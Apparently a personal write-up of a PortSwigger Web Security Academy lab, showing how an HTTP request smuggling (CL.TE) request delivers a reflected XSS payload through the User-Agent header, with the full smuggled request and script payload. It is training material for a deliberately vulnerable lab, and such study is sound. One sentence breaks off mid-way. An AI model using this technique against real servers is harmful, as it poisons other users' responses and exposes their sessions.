---
title: "HTTP Request Smuggling to Deliver Reflected XSS | PortSwigger"
description: >-
  HTTP Request Smuggling to Deliver Reflected XSS notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# HTTP Request Smuggling to Deliver Reflected XSS

### Exploiting HTTP Request Smuggling to Deliver Reflected XSS

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-deliver-reflected-XSS" %}

The lab is setting up a front-end server and a back-end server. /
The front-end **does not support chunked encoding**, which paves the way for an attack of **HTTP Request Smuggling**.

The application also has a vulnerability of **XSS reflected via the header&#x20;** **User-Agent**.

The goal is to **give a smuggled** request back-end so that **the next victim user request receives a response containing an XSS payload running `alert(1)`**.

The lab periodically generates requests for the

### XSS Vulnerability in User Agent

The `userAgent` field in the forms is reused directly in the response, allowing injection:

<figure><img src="../../.gitbook/assets/{0C96E8F7-4151-43E6-9BC6-5B3A26B3405F}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```html
<input required type="hidden" name="userAgent" value="Mozilla/5.0 (Windows NT 10.0; rv:128.0) Gecko/20100101 Firefox/128.0">
```
{% endcode %}

This payload is accepted and interpreted, confirming XSS vulnerability.

{% code overflow="wrap" %}
```html
"><script>alert(0)</script>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{AA572321-5F8B-4322-8A66-4EE390AE176C}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{6934551C-D6BF-44E9-9C6B-E2CCF09E5528}.png" alt=""><figcaption></figcaption></figure>

### **Objective of Attack**

The idea is to use smuggling to ensure that:

1. The front-end reads the request according to **Content-Length**.
2. The back-end reads according to **Transfer-Encoding: chunked**.
3. The smuggled request modifies the next request of the victim user.
4. The server then returns a response containing our XSS payload in the User-Agent header.

### **Smuggled Application Request**

You propose a POST query containing an empty body (`0/r/n/r/n`) to finish the chunked part, followed by the request for back-end

```http
POST / HTTP/1.1
Host: 0a03007904861a418091d63e00800003.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 172
Transfer-Encoding: chunked

0

GET /post?postId=6 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=tacWnPVGep8Me8A2MnkwA8hx5mrBU9la
User-Agent: "><script>alert(0)</script>
```

This second request (smuggled) will be interpreted by the back-end as forming part of the next request — the victim user's — allowing the XSS payload to be injected into the response it will receive.
